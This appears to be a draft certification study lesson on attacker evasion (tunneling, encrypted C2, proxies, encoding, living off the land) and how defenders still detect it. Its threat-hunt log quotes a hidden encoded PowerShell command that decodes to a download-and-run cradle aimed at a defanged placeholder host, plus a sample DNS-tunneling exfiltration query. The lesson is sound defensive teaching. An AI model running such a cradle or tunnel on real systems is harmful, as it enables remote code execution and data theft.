---
id: cbr-l-2.9
exam: cbrops
exam_version: "v1.2 (200-201 CCNACBR)"
objective_ids: [cbr-2.9]
lang: en
title: "Evasion and obfuscation: tunneling, encryption, proxies and encoding"
summary: "How attackers evade detection with protocol tunneling, encryption, proxies and anonymizers, encoding and obfuscation of scripts and files, and living-off-the-land techniques, and the signs that still give them away."
origin: ai-draft
sources:
  - url: https://attack.mitre.org/techniques/T1572/
    title: "Protocol Tunneling, technique T1572 (MITRE ATT&CK)"
    checked: 2026-11-25
    expect: ["protocol tunneling"]
  - url: https://attack.mitre.org/techniques/T1573/
    title: "Encrypted Channel, technique T1573 (MITRE ATT&CK)"
    checked: 2026-11-25
    expect: ["encrypted channel"]
  - url: https://attack.mitre.org/techniques/T1027/
    title: "Obfuscated Files or Information, technique T1027 (MITRE ATT&CK)"
    checked: 2026-11-25
    expect: ["obfuscat"]
review:
  expert: { by: "", date: "" }
  second: { by: "", date: "" }
status: draft
---

:::brief Scenario
A threat hunt at an energy company finds a server in the operations network that resolves thousands of strange subdomains each day, a PowerShell command line on an engineer's laptop that is one long block of random-looking characters, and HTTPS sessions from a jump host to a cloud provider address that last for days. None of these triggered an alert. The hunt lead asks the team to explain each finding: what evasion technique is being used, why the existing controls missed it, and what evidence still reveals it.
:::

## What you need to know

### Why attackers evade

Security tools look for known patterns: signatures, suspicious domains, readable commands, unusual ports. Evasion and obfuscation hide those patterns so that traffic and files look normal or unreadable, buying the attacker time.

### Protocol tunneling

**Protocol tunneling** wraps one protocol inside another that is allowed through the network (MITRE ATT&CK T1572). Examples:

- **DNS tunneling**: data encoded in subdomain labels of queries (`a8f3k2...data.example.com`) and in TXT record answers.
- **HTTP/HTTPS tunneling**: arbitrary traffic carried in web requests.
- **SSH tunneling and port forwarding**: carrying RDP or SMB through an SSH session.
- **ICMP tunneling**: data in echo request payloads.

Signs: high query volume, long and random-looking subdomains, many unique names under one domain, unusual record types (TXT, NULL), ICMP packets with large or varying payloads, long-lived SSH sessions to unexpected hosts.

### Encryption

Attackers use **encrypted channels** (T1573) such as TLS or custom encryption to hide C2 commands and stolen data from inspection. Even legitimate-looking HTTPS to a cloud service may carry C2. Signs that remain: destination reputation and age, certificate details (self-signed, newly issued, mismatched names), TLS client fingerprints, regular timing, data volume and direction, and the process that opened the connection.

### Proxies and anonymizers

Attackers route traffic through **proxies** (T1090): compromised hosts, rented servers, VPN services, TOR, or legitimate cloud and content delivery services (domain fronting), so the destination address seen on the network is not the real C2 server. Internally, an attacker may chain connections through compromised machines (internal proxies) to reach segmented networks. Signs: connections to TOR or VPN service addresses, hosts that suddenly start accepting and forwarding connections, mismatches between the TLS server name and the HTTP Host header.

### Encoding and obfuscation

**Obfuscation** (T1027) makes files and commands hard to read or match:

- **Encoding**: Base64, hex, URL encoding, XOR. A PowerShell `-EncodedCommand` parameter takes a Base64 string.
- **String manipulation**: splitting and concatenating strings, character substitution, random case, inserted escape characters.
- **Packing and encryption of executables**: the real code is unpacked only in memory, so file signatures do not match.
- **Steganography**: data hidden in images or other files.
- **Living off the land**: using built-in tools (PowerShell, WMI, certutil, rundll32) instead of custom malware, so activity looks like administration.

Encoding is reversible and is not encryption: anyone can decode Base64.

### Detection approach

| Technique | What it hides | What still shows |
|---|---|---|
| DNS tunneling | Data in DNS | Volume, label length, randomness, one domain |
| HTTPS C2 | Commands, data | Destination age, certificate, timing, process |
| Proxies / TOR | Real C2 location | Known proxy and TOR addresses, forwarding behavior |
| Encoded scripts | Readable command | Encoded parameters, script block logging after decoding |
| Packed files | Malware signature | Packer traits, high entropy, behavior in sandbox |
| Living off the land | Custom tools | Unusual parent and child processes, odd command lines |

### Evasion of endpoint and sandbox analysis

Malware also evades analysis tools. Samples may check whether they run in a virtual machine or sandbox (by looking for analysis tools, low memory, few user files or no mouse movement) and stay dormant if so. Others sleep for long periods before acting, so a short sandbox run sees nothing. Some disable or unhook security agents, clear event logs, or use timestomping to change file times. Each of these leaves its own traces: a cleared Security log produces event ID 1102 on Windows, and an agent that stops reporting is itself an alert worth investigating.

### Thinking like the attacker

When you review a detection, ask how an attacker would get around it. If a rule looks for the word "mimikatz" in command lines, a renamed binary evades it; a rule on access to the LSASS process memory does not care about the name. Prefer detections based on behavior that the attacker needs to perform, not on names and strings that the attacker can change freely.

## How it works in practice

The hunt team analyzes each finding.

```text
Finding 1: operations server OPS-SRV-02, DNS
  Queries last 24 h: 38,410 to *.t.cdn-metrics[.]example
  Sample: 4a6f686e5f646f655f6f70735f6c6f67.t.cdn-metrics[.]example  type TXT
  Average label length 32 hex chars, all unique
  Decoding first label (hex): "John_doe_ops_log"
  Verdict: DNS tunneling exfiltrating data in hex-encoded labels

Finding 2: engineer laptop ENG-LT-19, process command line
  powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA...
  Script block log (event 4104) shows decoded text:
    IEX (New-Object Net.WebClient).DownloadString('hxxps://files.update-svc[.]example/a.ps1')
  Verdict: Base64-encoded PowerShell downloading and running a remote script

Finding 3: jump host JMP-01, network
  TLS sessions to 198.51.100.77:443, duration 71 h, 12 MB out, 2 MB in
  Certificate: self-signed, CN=localhost, issued 3 days ago
  Process: sshd forwarding a local port to the session
  Verdict: encrypted tunnel through a rented server acting as proxy
```

### Why controls missed them

DNS is allowed everywhere and rarely inspected for volume. The encoded PowerShell did not match any string signature until it was decoded, but script block logging recorded the decoded version. The TLS session went to a normal port on a cloud address, so firewall rules allowed it. In each case, behavior (volume, encoding, duration, certificate) gave the technique away when someone looked.

### New detections

The team adds three rules: DNS queries with labels over 30 characters to a single domain more than 1,000 times per hour; PowerShell with `-enc` or `-EncodedCommand` from non-admin users; and TLS sessions longer than 12 hours to addresses with self-signed certificates.

:::warning Common pitfalls
- **Treating encoding as encryption.** Base64 and hex are trivially decoded.
- **Trusting allowed protocols.** DNS and HTTPS are favorite tunnels precisely because they are allowed.
- **Signature-only detection.** Obfuscation defeats static signatures; watch behavior.
- **Not logging decoded scripts.** Enable PowerShell script block logging to see what actually ran.
- **Ignoring built-in tools.** Living off the land looks like admin work; check parent processes and context.
:::

:::predict DNS-052 contains regular long-label queries from a non-inventory process, followed by TLS to one returned address; resolver logs identify the client workstation. Is command-and-control proven?
No. The sequence is suspicious and attributable to the workstation and process, but encrypted-session content and purpose remain unknown. Preserve resolver and endpoint records, check the destination against approved intelligence, and follow incident response criteria before containment. State the observed indicators without claiming unseen commands.
:::

:::exam-lens Exam focus
- Describe tunneling, encryption, proxies and obfuscation as evasion techniques.
- Recognize signs of DNS tunneling, encoded commands and proxied C2.
- Distinguish encoding from encryption.
- Suggest detections based on behavior rather than signatures.
:::

### Evidence review and competing explanations

In incident DNS-052, a workstation generated a burst of queries to a domain that has no business owner in the asset catalog. The first explanation is malicious command traffic. A competing explanation is a misconfigured inventory agent retrying a failed lookup. DNS logs show repeated long labels and consistent intervals, while endpoint records identify the process issuing the requests. The process is not the approved inventory agent, and the workstation owner confirms no planned software change. Those facts increase concern, but a query pattern by itself does not prove what the responses contained or whether a remote command was received. The resolver logs show mostly negative answers and one response with an address; flow records then show a short TLS connection to that address. Since the encrypted session hides content, the analyst records the observable chain and seeks endpoint process details and approved threat intelligence results. The analyst also checks for shared resolver infrastructure: a single busy recursive resolver can aggregate many client requests, so source attribution must use client-aware query logging. A safe response isolates only when the incident process authorizes it and preserves the current evidence. Blocking a domain without understanding its scope can disrupt unrelated services if the domain is shared. The conclusion should separate observed DNS activity, the process that generated it, and the still-unknown purpose of the TLS connection.

## Summary

- Tunneling hides traffic inside allowed protocols such as DNS, HTTPS, SSH and ICMP.
- Encryption hides content but not timing, volume, destinations or certificates.
- Proxies and TOR hide the real C2 location.
- Encoding, packing and living off the land defeat simple signatures.
- Behavioral evidence and decoded logs still reveal evasive activity.
